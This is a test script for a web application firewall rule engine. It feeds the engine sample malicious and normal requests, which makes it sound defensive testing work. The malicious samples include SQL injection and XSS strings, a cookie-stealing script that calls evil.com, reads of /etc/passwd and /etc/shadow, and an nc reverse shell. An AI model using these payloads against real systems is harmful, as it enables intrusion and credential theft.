"""
test_waf.py — Sample Test Cases for the WAF Rule Engine
---------------------------------------------------------
Run this script directly (no Flask needed) to see the WAF
engine in action with both malicious and normal requests.

Usage:
    python test_waf.py
"""

import sys
import os
sys.path.insert(0, os.path.dirname(__file__))

from waf_engine import WAFEngine, HTTPRequest


def run_test(waf, label, **kwargs):
    print(f"\n  {'─'*52}")
    print(f"  TEST: {label}")
    req = HTTPRequest(**kwargs)
    decision = waf.analyze(req)
    return decision


def main():
    print("\n" + "="*58)
    print("  🛡️  WAF RULE ENGINE — TEST SUITE")
    print("="*58)

    waf = WAFEngine("rules.json")

    # ── 1. SQL Injection Tests ─────────────────────────────────
    print("\n\033[1m[ SQL INJECTION TESTS ]\033[0m")

    run_test(waf, "Classic OR-based SQLi",
        method="GET",
        url="/login?username=admin'+OR+'1'='1&password=x",
        ip="10.0.0.1"
    )

    run_test(waf, "UNION SELECT Data Extraction",
        method="GET",
        url="/products?id=1 UNION SELECT username,password,email FROM users--",
        ip="10.0.0.1"
    )

    run_test(waf, "DROP TABLE Attack",
        method="POST",
        url="/api/update",
        body="table=users; DROP TABLE users;--",
        ip="10.0.0.2"
    )

    run_test(waf, "Stacked Query Injection",
        method="POST",
        url="/api/profile",
        body="name=John'; DELETE FROM sessions;--",
        ip="10.0.0.2"
    )

    # ── 2. XSS Tests ──────────────────────────────────────────
    print("\n\033[1m[ CROSS-SITE SCRIPTING (XSS) TESTS ]\033[0m")

    run_test(waf, "Script Tag XSS",
        method="POST",
        url="/comment",
        body='{"content": "<script>document.location=\'http://evil.com/steal?c=\'+document.cookie</script>"}',
        ip="10.0.0.3"
    )

    run_test(waf, "Event Handler XSS",
        method="POST",
        url="/profile/update",
        body='{"bio": "<img src=x onerror=alert(document.cookie)>"}',
        ip="10.0.0.3"
    )

    run_test(waf, "JavaScript Protocol XSS",
        method="GET",
        url='/redirect?url=javascript:alert("xss")',
        ip="10.0.0.4"
    )

    run_test(waf, "Iframe Injection",
        method="POST",
        url="/message",
        body='<iframe src="http://malicious-site.com/phishing"></iframe>',
        ip="10.0.0.4"
    )

    # ── 3. Command Injection Tests ────────────────────────────
    print("\n\033[1m[ COMMAND INJECTION TESTS ]\033[0m")

    run_test(waf, "Shell Operator Injection",
        method="GET",
        url="/ping?host=127.0.0.1; cat /etc/passwd",
        ip="10.0.0.5"
    )

    run_test(waf, "Path Traversal Attack",
        method="GET",
        url="/download?file=../../../../etc/shadow",
        ip="10.0.0.5"
    )

    run_test(waf, "Reverse Shell Attempt",
        method="POST",
        url="/execute",
        body="cmd=ls | nc -e /bin/bash 10.0.0.99 4444",
        ip="10.0.0.6"
    )

    # ── 4. Scanner / Bot Detection ────────────────────────────
    print("\n\033[1m[ BOT / SCANNER DETECTION TESTS ]\033[0m")

    run_test(waf, "sqlmap User-Agent",
        method="GET",
        url="/login",
        headers={"User-Agent": "sqlmap/1.7.6#stable (https://sqlmap.org)"},
        ip="10.0.0.7"
    )

    run_test(waf, "Nikto Scanner",
        method="GET",
        url="/admin",
        headers={"User-Agent": "Mozilla/5.00 (Nikto/2.1.6)"},
        ip="10.0.0.7"
    )

    # ── 5. Repeat Attacker (IP Ban) Test ─────────────────────
    print("\n\033[1m[ REPEAT ATTACKER / IP BAN TEST ]\033[0m")
    print("  (Sending 6 attacks from same IP to trigger auto-ban...)")

    for i in range(6):
        run_test(waf, f"Repeated Attack #{i+1} from 10.0.0.99",
            method="GET",
            url=f"/search?q=' OR 1=1--&attempt={i+1}",
            ip="10.0.0.99"
        )

    # ── 6. Normal / Legitimate Requests ───────────────────────
    print("\n\033[1m[ LEGITIMATE REQUEST TESTS ]\033[0m")

    run_test(waf, "Normal Search Query",
        method="GET",
        url="/search?q=blue+running+shoes&page=1",
        headers={"User-Agent": "Mozilla/5.0 Chrome/120.0"},
        ip="192.168.1.50"
    )

    run_test(waf, "Normal Login POST",
        method="POST",
        url="/login",
        body='{"username": "john_doe", "password": "MySecurePass123"}',
        headers={"User-Agent": "Mozilla/5.0 Firefox/121.0", "Content-Type": "application/json"},
        ip="192.168.1.51"
    )

    run_test(waf, "Normal API Request",
        method="GET",
        url="/api/users/42/profile",
        headers={"Authorization": "Bearer eyJhbGci...", "User-Agent": "MyApp/2.0"},
        ip="192.168.1.52"
    )

    run_test(waf, "Form Submission",
        method="POST",
        url="/contact",
        body="name=Alice+Smith&email=alice@example.com&message=Hello+there!",
        headers={"User-Agent": "Mozilla/5.0 Safari/605"},
        ip="192.168.1.53"
    )

    # ── Final Analytics ───────────────────────────────────────
    waf.print_analytics()

    print("\n\033[92m✅ All tests complete. Check waf.log for full structured logs.\033[0m\n")


if __name__ == "__main__":
    main()
